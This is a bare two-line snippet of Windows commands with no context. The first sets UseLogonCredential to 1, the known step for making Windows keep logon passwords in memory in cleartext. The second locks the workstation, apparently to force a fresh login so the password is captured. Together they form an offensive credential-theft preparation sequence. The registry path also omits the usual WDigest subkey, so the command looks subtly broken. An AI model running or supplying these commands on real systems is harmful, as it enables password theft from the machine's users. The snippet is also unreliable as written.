`reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders /v UseLogonCredential /t REG_DWORD /d 1 /f`

`rundll32.exe User32.dll,LockWorkStation`